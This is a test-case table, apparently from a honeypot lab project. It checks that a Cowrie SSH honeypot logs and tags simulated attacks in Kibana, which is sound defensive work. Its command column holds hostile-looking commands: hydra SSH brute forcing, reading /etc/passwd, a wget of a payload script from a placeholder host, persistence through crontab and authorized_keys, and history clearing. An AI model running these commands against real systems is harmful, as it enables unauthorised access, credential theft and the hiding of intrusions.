# Test Cases and Results

| ID | Test | Tool / Command | Expected result | Actual result | Evidence |
|----|------|----------------|-----------------|---------------|----------|
| TC1 | Port scan | nmap -sV -p 2222,2223 cowrie | Connection events logged | | screenshots/tc1.png |
| TC2 | SSH brute force | hydra -L users.txt -P pass.txt ssh://cowrie | Many login.failed; brute-force alert | | screenshots/tc2.png |
| TC3 | Successful login | ssh root@cowrie (toor) | login.success | | screenshots/tc3.png |
| TC4 | Recon commands | uname -a; cat /etc/passwd; id | command.input tagged T1082/T1087 | | screenshots/tc4.png |
| TC5 | Malware download | wget http://example.com/payload.sh | file_download; alert | | screenshots/tc5.png |
| TC6 | Persistence attempt | crontab -l; authorized_keys | Tagged T1053 | | screenshots/tc6.png |
| TC7 | Defense evasion | history -c; rm | Tagged T1070 | | screenshots/tc7.png |
| TC8 | Host isolation | Try to read real host files in shell | Emulated FS only | | screenshots/tc8.png |
| TC9 | Log persistence | docker compose restart | Old events still in Kibana | | screenshots/tc9.png |
| TC10 | Attacker classification | Open Attackers data view | IP typed with risk score | | screenshots/tc10.png |
